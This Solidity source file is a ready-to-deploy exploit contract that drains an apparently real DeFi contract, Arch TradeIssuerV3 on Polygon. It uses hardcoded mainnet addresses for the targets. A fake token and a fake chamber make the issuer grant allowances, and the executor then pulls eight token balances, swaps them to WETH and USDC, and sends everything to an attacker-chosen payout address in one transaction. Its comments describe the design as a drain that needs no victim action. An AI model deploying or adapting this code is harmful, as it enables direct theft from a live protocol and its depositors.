// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IChamberGodLike {
    function createChamber(
        string memory,
        string memory,
        address[] memory,
        uint256[] memory,
        address[] memory,
        address[] memory
    ) external returns (address);
    function isChamber(address) external view returns (bool);
    function isWizard(address) external view returns (bool);
}

interface ITradeIssuerV3Like {
    struct ContractCallInstruction {
        address payable _target;
        address _allowanceTarget;
        IERC20Like _sellToken;
        uint256 _sellAmount;
        IERC20Like _buyToken;
        uint256 _minBuyAmount;
        bytes _callData;
    }

    function mintFromToken(
        ContractCallInstruction[] memory _contractCallInstructions,
        address _chamber,
        address _issuerWizard,
        IERC20Like _baseToken,
        uint256 _maxPayAmount,
        uint256 _mintAmount
    ) external returns (uint256 baseTokenUsed);
}

interface ISwapRouter02Like {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params)
        external
        payable
        returns (uint256 amountOut);
}

/// @dev Minimal attacker ERC-20 used only to satisfy IssuerWizard.issue for an attacker-created chamber.
contract FakeTokenDrain {
    string public name = "ArchDrainFake";
    string public symbol = "ADF";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(uint256 supply) {
        balanceOf[msg.sender] = supply;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        if (allowed != type(uint256).max) allowance[from][msg.sender] = allowed - amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// @notice Atomic one-transaction drain of Arch TradeIssuerV3 on Polygon (chain id 137).
/// @dev The constructor does everything, so the deployment transaction is the exploit.
///      It creates a fake token + ChamberGod chamber, makes TradeIssuerV3 grant max allowances
///      to this contract for every reachable token, pulls all balances, swaps them to WETH/USDC,
///      and sends all proceeds to `payout`. No owner/keeper/victim action is required.
contract ArchDrainExecutor {
    address internal constant CHAMBER_GOD = 0x0C9Aa1e4B4E39DA01b7459607995368E4C38cFEF;
    address internal constant ISSUER_WIZARD = 0x60F56236CD3C1Ac146BD94F2006a1335BaA4c449;
    address internal constant TRADE_ISSUER = 0xdCB99117Ba207b996EE3c49eE6F8c0f1d371867A;
    address internal constant ROUTER = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;

    address internal constant WEB3 = 0xC4ea087fc2cB3a1D9ff86c676F03abE4F3EE906F;
    address internal constant CHAIN = 0x70A13201Df2364B634cb5Aac8d735Db3A654b30c;
    address internal constant FXADDY = 0xAb1B1680f6037006e337764547fb82d17606c187;
    address internal constant FXAEDY = 0x027aF1E12a5869eD329bE4c05617AD528E997D5A;
    address internal constant USDC = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
    address internal constant USDCE = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address internal constant WETH = 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619;
    address internal constant WBTC = 0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6;

    event Drained(address indexed token, uint256 amount);
    event Swapped(address indexed tokenIn, address indexed tokenOut, uint24 fee, uint256 amountIn, uint256 amountOut);
    event SwapFailed(address indexed tokenIn, address indexed tokenOut, uint24 fee, uint256 amountIn);
    event Sent(address indexed token, address indexed to, uint256 amount);

    constructor(address payable payout) {
        require(payout != address(0), "payout=0");
        require(block.chainid == 137, "chain-id!=137");
        require(IChamberGodLike(CHAMBER_GOD).isWizard(ISSUER_WIZARD), "wizard not registered");

        FakeTokenDrain fake = new FakeTokenDrain(10 ether);

        address[] memory cs = new address[](1);
        cs[0] = address(fake);
        uint256[] memory qs = new uint256[](1);
        qs[0] = 1 ether;
        address[] memory wz = new address[](1);
        wz[0] = ISSUER_WIZARD;
        address[] memory mg = new address[](1);
        mg[0] = address(this);

        address chamber = IChamberGodLike(CHAMBER_GOD).createChamber(
            "ArchDrain Chamber", "ADRAIN", cs, qs, wz, mg
        );
        require(IChamberGodLike(CHAMBER_GOD).isChamber(chamber), "chamber not registered");
        fake.approve(TRADE_ISSUER, 2 ether);

        address[8] memory toks = [WEB3, CHAIN, FXADDY, FXAEDY, USDC, USDCE, WETH, WBTC];
        ITradeIssuerV3Like.ContractCallInstruction[] memory ins =
            new ITradeIssuerV3Like.ContractCallInstruction[](8);
        bytes memory factoryCall = abi.encodeWithSignature("factory()");
        for (uint256 i = 0; i < 8; i++) {
            ins[i] = ITradeIssuerV3Like.ContractCallInstruction({
                _target: payable(ROUTER),
                _allowanceTarget: address(this),
                _sellToken: IERC20Like(toks[i]),
                _sellAmount: 1,
                _buyToken: IERC20Like(toks[i]),
                _minBuyAmount: 0,
                _callData: factoryCall
            });
        }

        ITradeIssuerV3Like(TRADE_ISSUER).mintFromToken(
            ins, chamber, ISSUER_WIZARD, IERC20Like(address(fake)), 2 ether, 1 ether
        );

        for (uint256 i = 0; i < 8; i++) {
            uint256 beforeBal = IERC20Like(toks[i]).balanceOf(TRADE_ISSUER);
            if (beforeBal > 0) {
                // ignore non-standard token return values; balance delta is checked below
                (bool ok,) = toks[i].call(
                    abi.encodeWithSelector(IERC20Like.transferFrom.selector, TRADE_ISSUER, address(this), beforeBal)
                );
                if (ok) {
                    uint256 pulled = IERC20Like(toks[i]).balanceOf(address(this));
                    if (pulled > 0) emit Drained(toks[i], pulled);
                }
            }
        }

        // Exit swaps to WETH/USDC; failures are caught so the drain still succeeds and
        // the unswapped token is returned to the payout address below.
        uint256 web3Bal = IERC20Like(WEB3).balanceOf(address(this));
        if (web3Bal > 0) {
            uint256 a = (web3Bal * 2500) / 10000;
            if (a > 0) _trySwap(WEB3, WETH, 3000, a);
            if (web3Bal > a) _trySwap(WEB3, WETH, 10000, web3Bal - a);
        }
        _trySwapAll(CHAIN, WETH, 3000);
        _trySwapAll(FXADDY, USDC, 500);
        _trySwapAll(FXAEDY, WETH, 500);
        _trySwapAll(WBTC, WETH, 500);
        _trySwapAll(USDCE, USDC, 100);

        for (uint256 i = 0; i < 8; i++) {
            uint256 bal = IERC20Like(toks[i]).balanceOf(address(this));
            if (bal > 0) {
                (bool ok,) = toks[i].call(abi.encodeWithSelector(IERC20Like.transfer.selector, payout, bal));
                if (ok) emit Sent(toks[i], payout, bal);
            }
        }
        uint256 fakeLeft = fake.balanceOf(address(this));
        if (fakeLeft > 0) fake.transfer(payout, fakeLeft);
    }

    function _trySwapAll(address tokenIn, address tokenOut, uint24 fee) internal {
        uint256 bal = IERC20Like(tokenIn).balanceOf(address(this));
        if (bal > 0) _trySwap(tokenIn, tokenOut, fee, bal);
    }

    function _trySwap(address tokenIn, address tokenOut, uint24 fee, uint256 amountIn) internal {
        (bool okApprove,) = tokenIn.call(
            abi.encodeWithSelector(IERC20Like.approve.selector, ROUTER, type(uint256).max)
        );
        if (!okApprove) {
            emit SwapFailed(tokenIn, tokenOut, fee, amountIn);
            return;
        }
        try ISwapRouter02Like(ROUTER).exactInputSingle(
            ISwapRouter02Like.ExactInputSingleParams({
                tokenIn: tokenIn,
                tokenOut: tokenOut,
                fee: fee,
                recipient: address(this),
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        ) returns (uint256 amountOut) {
            emit Swapped(tokenIn, tokenOut, fee, amountIn, amountOut);
        } catch {
            emit SwapFailed(tokenIn, tokenOut, fee, amountIn);
        }
    }
}
